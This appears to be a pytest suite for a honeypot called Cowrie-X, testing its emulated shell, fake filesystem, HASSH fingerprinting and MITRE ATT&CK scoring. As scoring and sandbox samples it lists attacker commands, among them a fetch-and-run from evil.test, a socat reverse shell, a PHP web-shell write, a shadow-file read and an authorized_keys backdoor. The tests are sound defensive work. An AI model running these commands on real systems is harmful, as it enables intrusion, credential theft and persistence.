"""Expanded unit tests covering Cowrie-X commands, VFS, HASSH, MITRE, limits, TTY, and CLI."""

from __future__ import annotations

import asyncio
import importlib
import json
import struct
import sys
import types
from pathlib import Path

import pytest

from cowriex import geoip
from cowriex.anomaly import CommandAnomalyDetector, extract_features
from cowriex.cli import main as cli_main
from cowriex.commands import CommandAdapter
from cowriex.commands.base import commands as cmd_registry
from cowriex.config import LLMSettings, load_settings
from cowriex.hassh import HASSHDNA, hassh_action_applies, infer_client_software, is_synthetic_hassh
from cowriex.mitre import (
    _normalize_homoglyphs,
    get_technique_info,
    score_auth_event,
    score_command,
    score_event,
)
from cowriex.sandbox import DockerSandbox, DockerSDKSandbox, FirecrackerSandbox, GVisorSandbox, create_sandbox
from cowriex.sensor.fingerprint import extract_hassh
from cowriex.sensor.limits import ConnectionLimiter
from cowriex.sensor.tty import TTYLogger, detect_fuzz
from cowriex.vfs import VirtualFileSystem
from cowriex.vfs_agent import VFSAgent, VFSContext


def test_vfs_path_traversal_and_deception_levels() -> None:
    assert VirtualFileSystem.resolve_path("../../../../etc/passwd", "/root") == "/"
    assert VirtualFileSystem.resolve_path("../../../", "/") == "/"
    assert VirtualFileSystem.resolve_path("notes.txt", "/root") == "/root/notes.txt"

    vfs_full = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    vfs_restricted = VirtualFileSystem.for_deception("restricted", seed_canary_keys=False)
    assert vfs_full.exists("/root/.aws/credentials")
    assert not vfs_restricted.exists("/root/.aws/credentials")


def test_command_adapter_core_linux_commands() -> None:
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")

    assert "uid=0(root)" in adapter.run("id")
    assert "root" in adapter.run("whoami")
    assert "Linux" in adapter.run("uname -a")
    assert adapter.run("echo hello world").strip() == "hello world"
    assert "prod-node-01" in adapter.run("hostname")
    assert adapter.run("pwd").strip().startswith("/")
    assert adapter.run("ls /etc")
    assert "AKIA" in adapter.run("cat /root/.aws/credentials")


def test_all_registered_commands_run_without_errors() -> None:
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    assert len(cmd_registry) >= 180
    for name in sorted(cmd_registry):
        adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")
        output = adapter.run(name)
        assert isinstance(output, str)


def test_registered_commands_with_common_arguments() -> None:
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")
    samples = {
        "ls -la /root": "prod_backup_credentials",
        "cat /etc/passwd": "root:",
        "head -n 2 /etc/passwd": "root:",
        "tail -n 2 /etc/os-release": "ID=ubuntu",
        "wc -l /etc/passwd": "/etc/passwd",
        "echo -n hello": "hello",
        "uname -a": "Linux",
        "hostname": "prod-node-01",
        "id": "uid=0(root)",
        "whoami": "root",
        "df -h": "/dev",
        "free -m": "Mem",
        "ps aux": "PID",
        "netstat -antp": "tcp",
        "crontab -l": "backup.sh",
        "iptables -L": "Chain INPUT",
        "env": "PATH=",
        "uptime": "load average",
        "passwd": "password updated",
        "dig example.com": "ANSWER SECTION",
        "nslookup example.com": "Address",
    }
    for command, expected in samples.items():
        assert expected in adapter.run(command), command

    assert "No such file" in adapter.run("head -n 2 /no/such/file")
    assert "No such file" in adapter.run("tail -n 2 /no/such/file")
    assert "No such file" in adapter.run("wc /no/such/file")
    adapter.stdin = "alpha\nbeta\ngamma\ndelta\n"
    assert adapter.run("head -n 2") == "alpha\nbeta\n"
    assert adapter.run("tail -n 1") == "delta\n"
    assert adapter.run("wc -l") == "4\n"
    adapter.stdin = ""


def test_hassh_dna_and_client_inference() -> None:
    dna = HASSHDNA()
    unknown = dna.lookup("00000000000000000000000000000000")
    assert unknown.get("threat_level") in ("unknown", "low", "")

    assert infer_client_software("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5")
    assert infer_client_software("SSH-2.0-Go")
    assert not hassh_action_applies("drop", 80, {"threat_level": "low"})
    assert hassh_action_applies("drop", 80, {"threat_level": "critical"})
    assert not hassh_action_applies("monitor", 80, {"threat_level": "critical"})


def test_mitre_homoglyph_normalization_and_empty_input() -> None:
    # Cyrillic 'а' (U+0430) and 'е' (U+0435) normalized to ASCII
    obfuscated = "wg\u0435t http://evil.test/\u0430.sh"
    normalized = _normalize_homoglyphs(obfuscated)
    assert "wget" in normalized
    scored = score_command(obfuscated)
    assert "T1105" in scored["mitre_techniques"]

    empty = score_command("")
    assert empty["risk_score"] == 0
    assert empty["mitre_techniques"] == []


def test_connection_limiter_per_ip_and_total() -> None:
    limiter = ConnectionLimiter(max_total=3, max_per_ip=2)
    assert limiter.acquire_nowait("10.0.0.1") is True
    assert limiter.acquire_nowait("10.0.0.1") is True
    assert limiter.acquire_nowait("10.0.0.1") is False  # per-IP cap hit
    assert limiter.acquire_nowait("10.0.0.2") is True
    assert limiter.acquire_nowait("10.0.0.3") is False  # global cap hit
    limiter.release_nowait("10.0.0.1")
    assert limiter.total == 2


def test_tty_logger_eviction_and_fuzz_detection(tmp_path: Path) -> None:
    tty = TTYLogger("sess-tty-1", max_log_bytes=40, log_dir=tmp_path)
    tty.record_input("id\n")
    tty.record_output("uid=0(root)\n")
    tty.record_output("x" * 35)
    tty.close()

    log_file = tmp_path / "sess-tty-1" / "tty.log"
    assert log_file.exists()
    assert detect_fuzz(b"\x00" * 120, "10.0.0.1") is True
    assert detect_fuzz(b"ls -la /root", "10.0.0.1") is False


def test_cli_version_init_stats_and_replay(tmp_path: Path, capsys) -> None:
    assert cli_main(["version"]) == 0
    assert "cowrie-x" in capsys.readouterr().out

    cfg_out = tmp_path / "demo.yaml"
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 0
    assert cfg_out.exists()
    # Without --force it should refuse overwrite
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 1
    assert cli_main(["init-config", "-o", str(cfg_out), "--force"]) == 0
    capsys.readouterr()  # flush prior init-config stdout

    events = tmp_path / "events.jsonl"
    events.write_text(
        json.dumps({"eventid": "cowriex.session.connect", "session": "s1", "src_ip": "1.2.3.4"}) + "\n",
        encoding="utf-8",
    )
    assert cli_main(["stats", str(events), "--json"]) == 0
    parsed = json.loads(capsys.readouterr().out)
    assert parsed["total_events"] == 1

    tty_file = tmp_path / "tty.log"
    tty_file.write_text("[100.000] IN: whoami\n[100.100] OUT: root\n", encoding="utf-8")
    cast_out = tmp_path / "demo.cast"
    assert cli_main(["replay", str(tty_file), "--asciinema", str(cast_out)]) == 0
    assert cast_out.exists()


def test_cli_watch_once_and_min_risk(tmp_path: Path, capsys) -> None:
    assert cli_main(["watch", str(tmp_path / "missing.jsonl"), "--once"]) == 1
    capsys.readouterr()

    events = tmp_path / "events.jsonl"
    rows = [
        {"eventid": "cowriex.session.connect", "session": "s1", "src_ip": "1.2.3.4", "risk_score": 0},
        {
            "eventid": "cowriex.honeytoken.access",
            "session": "s1",
            "src_ip": "1.2.3.4",
            "risk_score": 85,
            "mitre_techniques": ["T1552"],
            "input": "cat /root/.aws/credentials",
        },
    ]
    events.write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8")

    assert cli_main(["watch", str(events), "--once", "--min-risk", "70", "--no-color"]) == 0
    out = capsys.readouterr().out
    assert "cowriex.honeytoken.access" in out
    assert "T1552" in out
    assert "cowriex.session.connect" not in out


@pytest.mark.asyncio
async def test_vfs_agent_redaction_and_extra_commands(tmp_path: Path) -> None:
    from cowriex.config import LLMSettings
    from cowriex.geoip import enrich as geo_enrich
    from cowriex.vfs_agent import VFSAgent, VFSContext, redact_secrets

    redacted = redact_secrets("curl -H 'Authorization: Bearer secret_token_123456' AKIAIOSFODNN7EXAMPLE password=hunter2")
    assert "secret_token_123456" not in redacted
    assert "AKIAIOSFODNN7EXAMPLE" not in redacted
    assert "hunter2" not in redacted

    agent = VFSAgent(
        LLMSettings(),
        VFSContext(hostname="prod-node-01", os_version="Ubuntu 24.04.1 LTS", username="root", cwd="/root"),
    )
    try:
        out = await agent.run_command("uname -a")
        assert "Linux" in out
    finally:
        await agent.close()

    # GeoIP safe fallback for private IPs when DB is missing
    assert geo_enrich("127.0.0.1", str(tmp_path / "nonexistent.mmdb"))["country_code"] == "PV"

    # Extra Linux commands
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")
    for cmd in ("who", "w", "uptime", "free", "df", "env", "ps"):
        assert isinstance(adapter.run(cmd), str)


@pytest.mark.asyncio
async def test_live_scp_upload_quarantine(tmp_path: Path) -> None:
    import asyncssh

    from cowriex.config import Settings
    from cowriex.server import start_server

    async def _run() -> None:
        settings = Settings()
        settings.honeypot.listen_host = "127.0.0.1"
        settings.honeypot.ssh_port = 0
        settings.honeypot.host_key_path = str(tmp_path / "host_ed25519")
        settings.honeypot.tty_log_dir = str(tmp_path / "tty")
        settings.honeypot.download_dir = str(tmp_path / "downloads")
        settings.honeypot.auth_accept_after = 1
        settings.honeypot.banner_delay = 0.0
        settings.anomaly.enabled = False
        settings.output.jsonl_path = str(tmp_path / "events.jsonl")
        settings.output.console_enabled = False

        local_payload = tmp_path / "miner.sh"
        local_payload.write_bytes(b"#!/bin/sh\necho xmrig\n")

        server, bus = await start_server(settings)
        try:
            port = server.sockets[0].getsockname()[1]
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="root",
                password="password123",
                known_hosts=None,
                config=None,
                gss_host=None,
                preferred_auth="password",
            ) as conn:
                await asyncssh.scp(str(local_payload), (conn, "/tmp/miner.sh"))
            await asyncio.sleep(0.15)
        finally:
            server.close()
            await server.wait_closed()
            await bus.close()

        rows = [json.loads(ln) for ln in (tmp_path / "events.jsonl").read_text(encoding="utf-8").splitlines()]
        uploads = [r for r in rows if r.get("eventid") == "cowriex.session.file_upload"]
        assert len(uploads) == 1
        assert "miner.sh" in uploads[0]["filename"]
        assert Path(uploads[0]["outfile"]).exists()

    await _run()


def test_init_config_template_covers_new_settings(tmp_path: Path) -> None:
    cfg_out = tmp_path / "cowrie-x.yaml"
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 0
    cfg = load_settings(cfg_out)
    assert cfg.output.format == "cowriex"
    assert cfg.honeypot.enable_download_capture is True
    assert cfg.protocols.http.enabled is False
    assert cfg.protocols.dns.enabled is False


def test_cli_seed_honeyfs(tmp_path: Path) -> None:
    honeyfs = tmp_path / "honeyfs"
    assert cli_main(["seed-honeyfs", "-o", str(honeyfs), "--profile", "alpine-3.18"]) == 0
    assert (honeyfs / "etc").is_dir()
    assert any(path.is_file() for path in honeyfs.rglob("*"))


def test_geoip_db_path_arg_and_http_fallback_opt_in(monkeypatch) -> None:
    monkeypatch.delenv("GEOIP_HTTP_FALLBACK", raising=False)
    reloaded = importlib.reload(geoip)
    assert reloaded._GEOIP_HTTP_ENABLED is False
    monkeypatch.setattr(reloaded, "_geoip_reader", None)

    geo = reloaded.enrich("8.8.8.8", "")
    assert geo["country_code"] == "XX"
    assert reloaded.is_public_ip("8.8.8.8")
    assert not reloaded.is_public_ip("10.0.0.1")
    assert not reloaded.is_public_ip("not-an-ip")


def test_hassh_synthetic_filter_and_sighting() -> None:
    assert is_synthetic_hassh(None, None)
    assert is_synthetic_hassh("abc", "client:OpenSSH_9.6;server:x;unknown;none")
    assert is_synthetic_hassh("abc", "unknown-kex;unknown;unknown;none")
    assert not is_synthetic_hassh("0aa516aa4b28cae900741cb9578e527e", "sntrup761x25519-sha512@openssh.com;...")

    dna = HASSHDNA()
    dna.record_sighting("h1", "203.0.113.9")
    stats = dna.get_stats("h1")
    assert stats["count"] == 1
    assert dna.get_stats("missing") == {}


def _nl(items: list[str]) -> bytes:
    data = ",".join(items).encode()
    return struct.pack("!I", len(data)) + data


class _FakeConn:
    def __init__(self, info: dict[str, object] | None = None, kexinit: bytes = b"", kex: object = None) -> None:
        self._info = info or {}
        self._client_kexinit = kexinit
        if kex is not None:
            self._kex = kex

    def get_extra_info(self, name: str, default: object = None) -> object:
        return self._info.get(name, default)


def test_fingerprint_extract_hassh_paths() -> None:
    raw = (
        bytes([20])
        + b"\x00" * 16
        + _nl(["curve25519-sha256"])
        + _nl(["ssh-ed25519"])
        + _nl(["aes128-ctr"])
        + _nl(["aes128-ctr"])
        + _nl(["hmac-sha2-256"])
        + _nl(["hmac-sha2-256"])
        + _nl(["none"])
        + _nl(["none"])
        + b"\x00" * 5
    )
    hassh, algos = extract_hassh(_FakeConn(kexinit=raw))
    assert hassh and len(hassh) == 32
    assert algos == "curve25519-sha256;aes128-ctr;hmac-sha2-256;none"

    hassh2, algos2 = extract_hassh(
        _FakeConn(
            info={
                "kex_algs": ["curve25519-sha256"],
                "enc_algs": "aes128-ctr",
                "mac_algs": ["hmac-sha2-256"],
                "cmp_algs": ["none"],
            }
        )
    )
    assert hassh2 == hassh and algos2 == algos

    hassh3, algos3 = extract_hassh(
        _FakeConn(
            info={"recv_cipher": ["aes128-ctr"], "recv_mac": ["hmac-sha2-256"], "recv_compression": ["none"]},
            kex=types.SimpleNamespace(algorithm="curve25519-sha256"),
        )
    )
    assert hassh3 and algos3 == "curve25519-sha256;aes128-ctr;hmac-sha2-256;none"

    hassh4, algos4 = extract_hassh(
        _FakeConn(info={"client_version": "SSH-2.0-OpenSSH_9.6", "server_version": "SSH-2.0-OpenSSH_9.6"})
    )
    assert hassh4 and algos4 and algos4.startswith("client:SSH-2.0-OpenSSH_9.6;server:")
    assert is_synthetic_hassh(hassh4, algos4)


def test_pipe_filter_commands_with_stdin() -> None:
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")
    adapter.stdin = (
        "root:x:0:0:root:/root:/bin/bash\n"
        "admin:x:1000:1000::/home/admin:/bin/bash\n"
        "nobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\n"
    )
    assert adapter.run("grep root") == "root:x:0:0:root:/root:/bin/bash\n"
    assert "root" in adapter.run("grep -i ROOT")
    assert "nobody" not in adapter.run("grep -v nobody")
    assert adapter.run("grep -c root") == "1\n"
    assert adapter.run("grep -n root").startswith("1:root:")
    assert adapter.run("grep -F root").startswith("root:")
    assert adapter.run("grep nomatch") == ""

    assert adapter.run("cut -d: -f1") == "root\nadmin\nnobody\n"
    assert adapter.run("cut -d: -f1,3") == "root:0\nadmin:1000\nnobody:65534\n"
    assert adapter.run("cut -d: -f1-2").startswith("root:x\nadmin:x\n")
    assert adapter.run("cut -f1").startswith("root:x:0:0")
    assert adapter.run("cut -d: -f a,b") == ""

    assert adapter.run("tr a-z A-Z").startswith("ROOT:X:0:0:ROOT")
    assert ":" not in adapter.run("tr -d :")
    assert adapter.run("tr -s x") != ""

    assert adapter.run("sed 's/root/toor/g'").startswith("toor:x:0:0:toor")
    assert adapter.run("sed -n '1p'") == ""
    assert adapter.run("sed 's/ROOT/BOSS/i'").startswith("BOSS:x:0:0:root")

    assert adapter.run("sort").startswith("admin:")
    assert adapter.run("sort -r").startswith("root:")
    assert adapter.run("sort -n") != ""
    assert adapter.run("sort -u").startswith("admin:")

    assert adapter.run("uniq").startswith("root:")
    assert adapter.run("uniq -c").startswith("1 root:")
    assert adapter.run("uniq -d") == ""
    assert adapter.run("uniq -u").startswith("root:")

    assert adapter.run("awk -F: '{print $1}'") == "root\nadmin\nnobody\n"
    assert adapter.run("awk -F: '{print $1, $3}'") == "root 0\nadmin 1000\nnobody 65534\n"
    assert adapter.run("awk '{print $1}'").startswith("root:x:0:0")
    assert adapter.run("awk -F: '{print $99}'") == "\n\n\n"


def test_mitre_auth_and_event_scorers() -> None:
    assert get_technique_info("T1105")["name"] == "Ingress Tool Transfer"
    assert get_technique_info("NOPE") == {}

    scored = score_auth_event("root", 6, "password")
    assert "T1110" in scored["mitre_techniques"] and "T1078" in scored["mitre_techniques"]
    assert scored["risk_score"] == 43
    assert score_auth_event("unknownuser", 1, "strongpass")["risk_score"] == 0
    weak = score_auth_event("unknownuser", 2, "123456")
    assert weak["mitre_techniques"] == ["T1110"]
    assert weak["risk_score"] == 10
    admin = score_auth_event("admin", 1, "x")
    assert admin["mitre_techniques"] == ["T1078"]
    assert admin["risk_score"] == 15

    login = score_event("cowriex.login.failed", {"username": "root", "attempt": "5", "password": "toor"})
    assert "T1110" in login["mitre_techniques"]
    bad_attempt = score_event("cowriex.login.failed", {"username": "guest", "attempt": "abc"})
    assert bad_attempt["mitre_techniques"] == ["T1078"]
    assert "T1105" in score_event("cowriex.command.input", {"input": "wget http://evil.test/a.sh"})["mitre_techniques"]
    assert "T1033" in score_event("cowriex.command.exec", {"input": "id"})["mitre_techniques"]
    token = score_event("cowriex.honeytoken.access", {})
    assert token["risk_score"] == 85 and token["mitre_techniques"] == ["T1555"]
    assert score_event("cowriex.other", {})["risk_score"] == 0


def test_hassh_dna_database_shape_and_eviction() -> None:
    dna = HASSHDNA(max_seen=2)
    assert len(dna._KNOWN) == 33
    for hassh, entry in dna._KNOWN.items():
        assert len(hassh) == 32
        assert {"client_software", "botnet_family", "threat_level"} <= set(entry)
        assert entry["threat_level"] in {"low", "medium", "high", "critical"}
    for hassh in ("a", "b", "c"):
        dna.record_sighting(hassh, "203.0.113.1")
    assert dna.get_stats("a") == {}
    assert dna.get_stats("c")["count"] == 1


def test_mitre_pattern_coverage() -> None:
    samples = {
        "wget http://evil.test/a.sh": "T1105",
        "bash -c 'id'": "T1059.004",
        "python3 -c 'print(1)'": "T1059.004",
        "perl -e 'print 1'": "T1059.004",
        "chmod 777 /tmp/x": "T1222",
        "chown root /tmp/x": "T1222",
        "uname -a": "T1082",
        "cat /etc/os-release": "T1082",
        "free -m": "T1082",
        "whoami": "T1033",
        "cat /etc/passwd": "T1033",
        "netstat -antp": "T1046",
        "cat /etc/shadow": "T1003",
        "mimikatz": "T1003",
        "iptables -F": "T1562",
        "setenforce 0": "T1562",
        "ssh -p 2222 root@10.0.0.1": "T1021.004",
        "systemctl enable evil": "T1543.002",
        "xmrig --donate-level 1": "T1496",
        "echo '<?php system($_GET[c]); ?>' > /var/www/html/shell.php": "T1505.003",
        "socat TCP:1.2.3.4:4444 EXEC:sh": "T1090",
        "powershell.exe -nop": "T1059.001",
        "cmd /c whoami": "T1059.003",
        "gpg -c /root/data": "T1486",
        "cat /root/.aws/credentials": "T1555",
        "nc -l -p 4444": "T1571",
        "echo ssh-rsa AAA >> /root/.ssh/authorized_keys": "T1098",
    }
    for command, expected in samples.items():
        assert expected in score_command(command)["mitre_techniques"], command


def test_anomaly_training_state_and_corrupt_recovery(tmp_path: Path) -> None:
    assert len(extract_features("test")) == 16
    state = tmp_path / "anomaly.json"
    det = CommandAnomalyDetector(state_path=state, window_size=20)
    for i in range(12):
        result = det.score("ls -la" if i % 2 else "uname -a")
        assert "anomaly_score" in result
    assert det.stats["total_commands_analyzed"] == 12
    assert det.stats["model_ready"] is True
    saved = json.loads(state.read_text(encoding="utf-8"))
    assert saved["total_commands"] == 10

    det.score("id")
    det.save()
    saved = json.loads(state.read_text(encoding="utf-8"))
    assert saved["total_commands"] == 13

    det2 = CommandAnomalyDetector(state_path=state, window_size=20)
    assert det2.stats["total_commands_analyzed"] == 13
    assert det2.stats["model_ready"] is False

    state.write_text("not-json", encoding="utf-8")
    assert CommandAnomalyDetector(state_path=state, window_size=20).stats["total_commands_analyzed"] == 0
    state.write_text("[1, 2]", encoding="utf-8")
    assert CommandAnomalyDetector(state_path=state, window_size=20).stats["total_commands_analyzed"] == 0


@pytest.mark.asyncio
async def test_sandbox_factory_and_runtimes(monkeypatch) -> None:
    assert isinstance(create_sandbox("docker"), DockerSandbox)
    assert isinstance(create_sandbox("firecracker"), FirecrackerSandbox)
    assert isinstance(create_sandbox("gvisor"), (GVisorSandbox, DockerSandbox))

    gv = GVisorSandbox()
    gv._available = False
    code, out = await gv.execute("id", "/root")
    assert code == 1 and "gVisor" in out

    fc = FirecrackerSandbox()
    fc._available = False
    code, out = await fc.execute("id", "/root")
    assert code == 1 and "Firecracker" in out
    fc._available = True
    code, out = await fc.execute("id", "/root")
    assert code == 1 and "VM image" in out

    class _FakeProc:
        returncode = 0

        async def communicate(self) -> tuple[bytes, bytes]:
            return (b"uid=0(root)\n", b"")

        def kill(self) -> None:
            return None

    async def _fake_exec(*args: object, **kwargs: object) -> _FakeProc:
        return _FakeProc()

    from cowriex import sandbox as sandbox_module

    monkeypatch.setattr(sandbox_module.asyncio, "create_subprocess_exec", _fake_exec)
    code, out = await DockerSandbox().execute("id", "/root")
    assert code == 0 and "uid=0(root)" in out

    monkeypatch.setitem(sys.modules, "docker", None)
    code, out = await DockerSDKSandbox().execute("id", "/root")
    assert code == 0 and "uid=0(root)" in out

    class _SlowProc(_FakeProc):
        async def communicate(self) -> tuple[bytes, bytes]:
            await asyncio.sleep(1.0)
            return (b"", b"")

    async def _slow_exec(*args: object, **kwargs: object) -> _SlowProc:
        return _SlowProc()

    monkeypatch.setattr(sandbox_module.asyncio, "create_subprocess_exec", _slow_exec)
    slow = DockerSandbox()
    slow.timeout = 0.05
    code, out = await slow.execute("sleep 5", "/root")
    assert code == 124 and "timeout" in out.lower()


@pytest.mark.asyncio
async def test_vfs_agent_gemini_and_litellm_paths(monkeypatch) -> None:
    ctx = VFSContext(hostname="prod-node-01", os_version="Ubuntu 24.04.1 LTS")

    class _FakeResp:
        def __init__(self, data: dict[str, object]) -> None:
            self._data = data

        def raise_for_status(self) -> None:
            return None

        def json(self) -> dict[str, object]:
            return self._data

    class _FakeClient:
        def __init__(self, data: dict[str, object]) -> None:
            self.calls: list[tuple[str, dict[str, object]]] = []
            self._data = data

        async def post(self, url: str, **kwargs: object) -> _FakeResp:
            self.calls.append((url, kwargs))
            return _FakeResp(self._data)

        async def aclose(self) -> None:
            return None

    gemini_agent = VFSAgent(
        LLMSettings(provider="gemini", model="gemini-1.5-flash", api_key="gem-key", enable_sandbox=False),
        ctx,
    )
    await gemini_agent._client.aclose()
    fake_client = _FakeClient({"candidates": [{"content": {"parts": [{"text": "gem-output"}]}}]})
    gemini_agent._client = fake_client
    output, mode = await gemini_agent.run_command_with_mode("mysterytool --flag")
    assert output == "gem-output" and mode == "llm"
    _url, kwargs = fake_client.calls[0]
    assert kwargs["params"] == {"key": "gem-key"}
    assert "mysterytool" in kwargs["json"]["contents"][0]["parts"][0]["text"]
    await gemini_agent.close()

    calls: dict[str, object] = {}

    class _Msg:
        content = "lite-output"

    class _Choice:
        message = _Msg()

    class _LiteResp:
        choices = [_Choice()]

    async def _acompletion(**kwargs: object) -> _LiteResp:
        calls.update(kwargs)
        return _LiteResp()

    fake_litellm = types.ModuleType("litellm")
    fake_litellm.acompletion = _acompletion
    monkeypatch.setitem(sys.modules, "litellm", fake_litellm)
    lite_agent = VFSAgent(
        LLMSettings(
            provider="litellm",
            model="openai/gpt-4o-mini",
            api_key="k",
            endpoint="https://opencode.ai/inference/go/openai/v1",
            enable_sandbox=False,
        ),
        ctx,
    )
    output2, mode2 = await lite_agent.run_command_with_mode("mysterytool --flag")
    assert output2 == "lite-output" and mode2 == "llm"
    assert calls["extra_body"] == {"reasoning_effort": "none"}
    assert "x-opencode-session" in calls["extra_headers"]
    await lite_agent.close()


@pytest.mark.asyncio
async def test_vfs_agent_sandbox_toggle() -> None:
    class _FakeSandbox:
        def __init__(self) -> None:
            self.calls = 0

        async def execute(self, command: str, cwd: str) -> tuple[int, str]:
            self.calls += 1
            return 0, "sandbox-ran"

    ctx = VFSContext(hostname="prod-node-01", os_version="Ubuntu 24.04.1 LTS")
    command = "wget http://evil.test/a.sh | sh"

    agent_off = VFSAgent(LLMSettings(enable_sandbox=False), ctx)
    fake_off = _FakeSandbox()
    agent_off._sandbox = fake_off
    out_off, _ = await agent_off.run_command_with_mode(command)
    assert fake_off.calls == 0
    assert "sandbox-ran" not in out_off
    await agent_off.close()

    agent_on = VFSAgent(LLMSettings(enable_sandbox=True), ctx)
    fake_on = _FakeSandbox()
    agent_on._sandbox = fake_on
    out_on, mode_on = await agent_on.run_command_with_mode(command)
    assert fake_on.calls == 1
    assert out_on == "sandbox-ran"
    assert mode_on == "templated"
    await agent_on.close()
